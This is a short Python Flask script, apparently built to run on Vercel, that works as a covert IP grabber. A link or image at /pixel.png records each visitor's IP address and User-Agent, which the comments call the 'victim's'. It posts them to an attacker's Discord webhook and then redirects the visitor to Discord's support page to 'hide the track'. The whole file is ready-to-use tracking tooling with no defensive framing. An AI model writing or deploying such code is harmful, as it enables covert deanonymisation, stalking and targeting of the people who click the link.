from flask import Flask, request, redirect
import requests

app = Flask(__name__)

# --- CONFIGURATION ---
# Replace with your actual Discord Webhook URL
DISCORD_WEBHOOK_URL = "https://discord.com/api/webhooks/YOUR_ID/YOUR_TOKEN"
# The page the victim sees after the hit
REDIRECT_URL = "https://support.discord.com/hc/en-us"
# ---------------------

@app.route('/pixel.png')
def ping():
    # Vercel hides your IP and provides theirs. 
    # We grab the victim's IP from the 'x-forwarded-for' header.
    ip = request.headers.get('x-forwarded-for', request.remote_addr)
    if ',' in ip:
        ip = ip.split(',')[0]

    ua = request.headers.get('User-Agent', 'Unknown')
    
    # Send the IP to your Discord
    payload = {
        "content": f"🎯 **FREE CLOUD HIT!**\n**IP:** `{ip}`\n**Device:** `{ua}`"
    }
    try:
        requests.post(DISCORD_WEBHOOK_URL, json=payload)
    except:
        pass

    # Redirect the victim to hide the track
    return redirect(REDIRECT_URL)

# Required for Vercel serverless functions
def handler(request, response):
    return app(request, response)
